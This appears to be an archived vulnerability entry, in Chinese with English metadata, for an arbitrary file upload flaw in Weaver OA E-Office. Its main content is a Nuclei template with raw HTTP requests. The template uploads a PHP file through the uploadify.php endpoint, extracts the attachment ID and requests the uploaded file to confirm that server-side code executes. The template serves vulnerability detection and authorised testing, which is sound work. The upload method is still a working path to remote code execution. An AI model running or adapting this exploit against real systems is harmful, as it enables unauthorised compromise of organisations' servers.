---
title: 'weaver-jquery-file-upload: OA E-Office jQuery - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: OA E-Office jQuery
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-jquery-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/qGtNj508hR7baOrZkzWCR1_OTGRSh9t95_ySNXkJ2W3b5LXJJPN9iRZZvttlaGCSgc9ZuvNCN3dzu55iwtEOzp-nBYRajfl8UzRGlvBh1gMwKQvbLg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-jquery-file-upload.yaml
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
- https://github.com/projectdiscovery/nuclei-templates
- https://www.exploit-db.com/exploits/45584
- https://blog.detectify.com/industry-insights/jquery-file-upload-a-tale-of-three-vulnerabilities/
- https://github.com/blueimp/jQuery-File-Upload/blob/master/VULNERABILITIES.md
- https://www.rapid7.com/db/modules/exploit/unix/webapp/jquery_file_upload/
- https://vulners.com/nuclei/NUCLEI:CVE-2023-2648
- https://pentest-tools.com/vulnerabilities-exploits/weaver-e-office-95-remote-code-execution_3156
- https://github.com/sunyixuan1228/cve/blob/main/weaver.md
---

# weaver-jquery-file-upload: OA E-Office jQuery - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qGtNj508hR7baOrZkzWCR1_OTGRSh9t95_ySNXkJ2W3b5LXJJPN9iRZZvttlaGCSgc9ZuvNCN3dzu55iwtEOzp-nBYRajfl8UzRGlvBh1gMwKQvbLg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OA E-Office jQuery
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Arbitrary File Upload in OA E-Office jQuery.

## PoC

```yaml
id: weaver-jquery-file-upload

info:
  name: OA E-Office jQuery - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: Arbitrary File Upload in OA E-Office jQuery.
  reference:
    - https://github.com/w-digital-scanner/w9scan/blob/master/plugins/weaver_oa/2158.py
  classification:
    cpe: cpe:2.3:a:weaver:e-office:*:*:*:*:*:*:*:*
    cwe-id: CWE-434
  metadata:
    verified: true
    max-request: 3
    fofa-query: app="泛微-EOffice"
    product: e-office
    vendor: weaver
  tags: weaver,e-office,oa,instrusive,rce,intrusive,vuln

variables:
  filename: "{{to_lower(rand_base(5))}}"
  string: "{{randstr}}"

http:
  - raw:
      - |
        GET /inc/jquery/uploadify/uploadify.php HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /inc/jquery/uploadify/uploadify.php HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
        Accept: */*
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryjetvpuye
        Accept-Encoding: gzip

        ------WebKitFormBoundaryjetvpuye
        Content-Disposition: form-data; name="Filedata"; filename="{{filename}}.php"
        Content-Type: application/octet-stream

        <?php echo "{{string}}";unlink(__FILE__);?>
        ------WebKitFormBoundaryjetvpuye--
      - |
        GET /attachment/{{attachmentID}}/{{filename}}.php HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: regex
        name: attachmentID
        internal: true
        regex:
          - "[0-9]{10}"

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200"
          - "status_code_3 == 200 && contains(body_3,'{{string}}')"
        condition: and
# digest: 4a0a00473045022100b6b7ed8f057a6a9c3c6776360dadfc03eedc8c727de3f484fe9ba455656e0841022035bb58d371c0e93c0a9099061856fd4db1fdd6068a4d42fde5384ec698431a6a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-jquery-file-upload-oa-e-office-jquery-arbitrary-file-upload.yaml`](../../pocs/2025/2025_weaver-jquery-file-upload-oa-e-office-jquery-arbitrary-file-upload.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-jquery-file-upload.yaml
- https://fortiguard.fortinet.com/encyclopedia/ips/56103
- https://github.com/projectdiscovery/nuclei-templates
- https://www.exploit-db.com/exploits/45584
- https://blog.detectify.com/industry-insights/jquery-file-upload-a-tale-of-three-vulnerabilities/
- https://github.com/blueimp/jQuery-File-Upload/blob/master/VULNERABILITIES.md
- https://www.rapid7.com/db/modules/exploit/unix/webapp/jquery_file_upload/
- https://vulners.com/nuclei/NUCLEI:CVE-2023-2648
- https://pentest-tools.com/vulnerabilities-exploits/weaver-e-office-95-remote-code-execution_3156
- https://github.com/sunyixuan1228/cve/blob/main/weaver.md
